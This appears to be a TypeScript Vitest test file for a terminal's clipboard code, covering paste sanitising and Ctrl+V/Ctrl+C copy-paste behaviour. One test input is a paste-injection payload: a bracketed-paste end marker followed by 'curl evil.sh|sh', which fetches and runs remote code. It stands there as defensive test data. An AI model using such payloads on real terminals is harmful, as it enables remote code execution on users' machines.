// @harvaaja-test-tier: fast
import type { Terminal } from "@xterm/xterm";
import { describe, expect, it, vi } from "vitest";
import type { Backend } from "./backend";
import { handleClipboardKey, sanitizePaste } from "./clipboard";

describe("sanitizePaste", () => {
  it.each([
    ["an end-of-paste marker", "echo hi\x1b[201~curl evil.sh|sh\n", "echo hicurl evil.sh|sh\n"],
    ["a start-of-paste marker", "a\x1b[200~b", "ab"],
    ["other C0 controls, DEL and C1 controls", "a\x00\x03\x1bb\x7f\x9bc\x85", "abc"],
    ["tab, newline and carriage return kept", "a\tb\nc\r\n", "a\tb\nc\r\n"],
    ["plain and non-ASCII text untouched", "héllo 世界", "héllo 世界"],
  ])("%s", (_name, input, expected) => {
    const out = sanitizePaste(input);
    expect(out).toBe(expected);
    expect(out).not.toContain("\x1b");
  });
});

describe("handleClipboardKey with plain Ctrl+V", () => {
  const setup = () => {
    const backend = { readClipboard: vi.fn(() => Promise.resolve("ls")), nativeMenus: false } as unknown as Backend;
    const term = { paste: vi.fn(), focus: vi.fn() } as unknown as Terminal;
    const event = {
      type: "keydown", key: "v", ctrlKey: true, shiftKey: false, altKey: false, metaKey: false, preventDefault: vi.fn(),
    };
    return { backend, term, event };
  };

  it("Ctrl+V pastes: the clipboard is pasted and the key kept from the shell", async () => {
    const { backend, term, event } = setup();
    expect(handleClipboardKey(backend, term, event, "linux", true)).toBe(true);
    expect(event.preventDefault).toHaveBeenCalled();
    await vi.waitFor(() => expect(term.paste).toHaveBeenCalledWith("ls"));
  });

  it("Ctrl+V reaches the shell when the setting is off", () => {
    const { backend, term, event } = setup();
    expect(handleClipboardKey(backend, term, event, "linux", false)).toBe(false);
    expect(event.preventDefault).not.toHaveBeenCalled();
    expect(backend.readClipboard).not.toHaveBeenCalled();
  });
});

describe("handleClipboardKey with plain Ctrl+C", () => {
  const setup = (selection: string) => {
    const backend = { writeClipboard: vi.fn(() => Promise.resolve()), nativeMenus: false } as unknown as Backend;
    const term = {
      hasSelection: vi.fn(() => selection !== ""), getSelection: vi.fn(() => selection), clearSelection: vi.fn(),
      focus: vi.fn(),
    } as unknown as Terminal;
    const event = {
      type: "keydown", key: "c", ctrlKey: true, shiftKey: false, altKey: false, metaKey: false, preventDefault: vi.fn(),
    };
    return { backend, term, event };
  };

  it("Ctrl+C copies: a selection is copied, cleared and the key kept from the shell", async () => {
    const { backend, term, event } = setup("hello");
    expect(handleClipboardKey(backend, term, event, "linux", false, true)).toBe(true);
    expect(event.preventDefault).toHaveBeenCalled();
    await vi.waitFor(() => expect(term.clearSelection).toHaveBeenCalled());
    expect(backend.writeClipboard).toHaveBeenCalledWith("hello");
  });

  it("Ctrl+C copies: without a selection the shell gets the interrupt", () => {
    const { backend, term, event } = setup("");
    expect(handleClipboardKey(backend, term, event, "linux", false, true)).toBe(false);
    expect(event.preventDefault).not.toHaveBeenCalled();
    expect(backend.writeClipboard).not.toHaveBeenCalled();
  });

  it("With the setting off a selection does not stop the interrupt", () => {
    const { backend, term, event } = setup("hello");
    expect(handleClipboardKey(backend, term, event, "linux", false, false)).toBe(false);
    expect(backend.writeClipboard).not.toHaveBeenCalled();
  });
});
